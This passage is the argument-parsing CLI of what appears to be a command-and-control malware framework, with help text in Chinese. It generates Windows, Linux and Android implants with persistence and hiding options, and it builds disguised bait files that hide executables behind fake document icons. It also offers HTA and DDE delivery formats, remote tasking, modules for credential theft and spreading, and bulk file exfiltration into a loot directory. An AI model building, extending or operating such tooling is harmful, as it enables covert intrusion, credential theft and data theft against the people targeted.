    gp.add_argument("--resolver", help="DNS 传输使用的解析器地址")
    gp.add_argument("--resolver-port", type=int, default=53)
    gp.add_argument("--icon", default=None, help="exe 图标文件 (.ico)")
    gp.add_argument("--console", action="store_true",
                    help="exe 保留控制台窗口（默认无窗口，仅调试用）")
    gp.add_argument("--lang", default="cs", choices=["cs", "linux"],
                    help="植入体形态: cs=C# 原生 exe(加壳约 156KB，需 .NET Framework 4.0+) / "
                         "linux=单 .py（约 74KB，curl|python3 一行命令可跑）")
    gp.add_argument("--pkg", default=None,
                    help="apk 轨包名（默认 com.android.systemupdate）")
    gp.add_argument("--label", default=None,
                    help="apk 轨桌面显示名（默认「系统更新」）")
    gp.add_argument("--autopersist", action="store_true",
                    help="首次运行自动安装持久化")
    gp.add_argument("--autohide", action="store_true",
                    help="首次运行自动迁移到隐藏目录")
    gp.add_argument("--persist-method", default=None,
                    help="持久化方式: auto/run/run_hklm/startup/schtask/service")
    gp.add_argument("--debug", action="store_true", help="植入体开启调试输出")
    gp.set_defaults(func=cmd_gen)

    bp = sub.add_parser("bait", help="一条命令产出成品投递包（文档伪装 + 隐藏 exe + 快捷方式）")
    bp.add_argument("--host", default=None,
                    help="团队服务器域名或 IP，不填用配置里的 default_payload_host")
    bp.add_argument("--port", type=int, default=None,
                    help="回连端口，不填用配置里的 tcp_port（默认 8443）")
    bp.add_argument("--transport", default="tcp",
                    choices=["tcp", "http", "https", "dns"])
    bp.add_argument("--mode", default="session", choices=["session", "beacon"])
    bp.add_argument("--sleep", type=int, default=5)
    bp.add_argument("--jitter", type=int, default=20)
    bp.add_argument("--kind", default="pdf",
                    choices=["pdf", "doc", "xls", "ppt", "txt", "csv", "rtf", "md",
                             "img", "psd", "zip", "rar", "iso", "msi", "apk",
                             "mp4", "mp3", "eml", "html", "folder"],
                    help="伪装成哪类文件（决定图标与扩展名）")
    bp.add_argument("--name", help="样本内部名（默认随机）")
    bp.add_argument("--name-display", help="受害者看到的文件名（默认从名字池随机）")
    bp.add_argument("--out", help="输出目录（默认当前目录）")
    bp.add_argument("--cache-dir", help="存放真身的隐藏子目录名（默认随机 .cache_xxxx）")
    bp.add_argument("--dns-domain")
    bp.add_argument("--relay-port", type=int, default=0)
    bp.add_argument("--no-persist", action="store_true",
                    help="不自动安装持久化（默认安装）")
    bp.set_defaults(func=cmd_bait)

    dp = sub.add_parser("deliver",
                        help="生成特殊投递文件（19 种，见 delivery.KINDS）")
    dp.add_argument("--kind", default="hta", choices=sorted(delivery_kinds()),
                    help="投递形态")
    dp.add_argument("--exe", default=None, help="现成载荷 exe（不给则需 --host 现场编译）")
    dp.add_argument("--host", default=None, help="团队服务器地址（现场编译载荷时必填）")
    dp.add_argument("--port", type=int, default=None,
                    help="回连端口，不填用配置里的 tcp_port（默认 8443）")
    dp.add_argument("--transport", default="tcp",
                    choices=["tcp", "http", "https", "dns"])
    dp.add_argument("--mode", default="beacon", choices=["session", "beacon"])
    dp.add_argument("--sleep", type=int, default=5)
    dp.add_argument("--jitter", type=int, default=20)
    dp.add_argument("--lang", default="cs", choices=["cs", "linux"],
                    help="现场编译时用哪种植入体（默认 cs，加壳约 156KB；"
                         "linux 产出单 .py，供 curl|python3 投递）")
    dp.add_argument("--lite", action="store_true",
                    help="预留参数（当前两条轨都不再区分 lite 形态）")
    dp.add_argument("--name", help="样本内部名（默认随机）")
    dp.add_argument("--name-display", help="受害者看到的文件名（不含扩展名）")
    dp.add_argument("--out", help="输出目录（默认当前目录）")
    dp.add_argument("--dns-domain")
    dp.add_argument("--vol", default=None, help="iso/img/zip 卷标（默认 DATA）")
    dp.add_argument("--decoy", default=None, help="iso/img/zip 诱饵目录名（默认 资料）")
    dp.add_argument("--bait", default=None,
                    help="诱饵真文件（合同/发票/图片），原样放进 iso/img/zip 的诱饵目录")
    dp.add_argument("--icon-kind", default="folder",
                    help="iso 内图标类型（folder/pdf/doc/zip…，见 bait.KINDS）")
    dp.add_argument("--unc", default=None, help="url/reg 形态指向的 UNC / 绝对路径")
    dp.add_argument("--cmd", default=None, help="docm 形态的 DDE 命令（默认拉起载荷）")
    dp.add_argument("--title", default=None, help="hta/htm 形态的窗口标题")
    dp.set_defaults(func=cmd_deliver)

    lp = sub.add_parser("sessions", help="列出会话")
    lp.set_defaults(func=cmd_sessions)

    pp = sub.add_parser("packs", help="列出可下发的运行时能力包")
    pp.set_defaults(func=cmd_packs)

    ep = sub.add_parser("extend", help="给在线会话下发能力包（运行时注入新命令）")
    ep.add_argument("session", help="会话 ID")
    ep.add_argument("pack", help="能力包名: net/cred/av/ui/spread/reg")
    ep.add_argument("-w", "--wait", action="store_true", help="等待并打印结果")
    ep.set_defaults(func=cmd_extend)

    tp = sub.add_parser("task", help="下发任务")
    tp.add_argument("session")
    tp.add_argument("cmd")
    tp.add_argument("rest", nargs="*")
    tp.add_argument("-w", "--wait", action="store_true", help="等待并打印结果")
    tp.set_defaults(func=cmd_task)

    rp = sub.add_parser("result", help="查看任务结果")
    rp.add_argument("task_id", type=int)
    rp.set_defaults(func=cmd_result)

    # ---------------------------------------------------------- 文件传输 --
    fp = sub.add_parser("pull", help="把目标机文件拉回本地 loot 目录")
    fp.add_argument("session")
    fp.add_argument("path", help="目标机上的文件路径")
    fp.add_argument("-n", "--name", default="", help="本地保存名（默认沿用原名）")
    fp.add_argument("-t", "--timeout", type=int, default=180, help="超时秒数")
    fp.set_defaults(func=cmd_pull)

    up = sub.add_parser("push", help="把本地文件推到目标机")
    up.add_argument("session")
    up.add_argument("local", help="本地文件路径")
    up.add_argument("remote", help="目标机上的落盘路径")
    up.add_argument("-t", "--timeout", type=int, default=180)
    up.set_defaults(func=cmd_push)

    gp2 = sub.add_parser("grab", help="按通配符批量打包拉回（目标机打 zip）")
    gp2.add_argument("session")
    gp2.add_argument("patterns", help='分号分隔，如 "*.docx;*.xlsx;*.pdf"')
    gp2.add_argument("-r", "--root", default="", help="搜索根目录，默认当前目录")
    gp2.add_argument("-m", "--max-mb", type=int, default=50, help="打包体积上限")
    gp2.add_argument("-t", "--timeout", type=int, default=600)
    gp2.set_defaults(func=cmd_grab)

    # ---------------------------------------------------------- 情报收集 --
    cp2 = sub.add_parser("collect", help="自动情报收集，落盘为 recon_*.json")
    cp2.add_argument("session")
    cp2.add_argument("-s", "--scope", default="basic",
                     choices=["basic", "all", "creds"],
                     help="basic=主机网络 / all=加软件自启动服务 / creds=加凭据线索")
    cp2.add_argument("--no-save", action="store_true", help="只看结果不落盘")
    cp2.add_argument("-t", "--timeout", type=int, default=600)
    cp2.set_defaults(func=cmd_collect)

    lsp = sub.add_parser("loot", help="列出已回收的文件")
    lsp.add_argument("-d", "--download", default="", help="导出指定文件到当前目录")
    lsp.set_defaults(func=cmd_loot)

    wp = sub.add_parser("watch", help="监听事件流")
    wp.set_defaults(func=cmd_watch)

    cp = sub.add_parser("console", help="打开 Web 控制台")
    cp.set_defaults(func=cmd_console)

    args = p.parse_args(argv)
    if not getattr(args, "func", None):
        p.print_help()
        return 1
    try:
        return args.func(args) or 0
    except SystemExit:
        raise
    except KeyboardInterrupt:
        # Ctrl-C 是操作员主动中断，不该刷 traceback
        print("\n[!] 已中断")
        return 130
    except Exception as exc:
        # 统一兜底：构建失败（RuntimeError）、文件不存在（OSError）、
        # 参数类型不对（ValueError/KeyError）在 CLI 里都是使用问题，
        # 需要一句人话提示而不是一整屏 traceback。
        #
        # 只有带 YJ_DEBUG=1 时才打完整栈，方便我自己排查。
        if os.environ.get("YJ_DEBUG"):
            import traceback
            traceback.print_exc()
        print("[!] %s: %s" % (type(exc).__name__, exc), file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
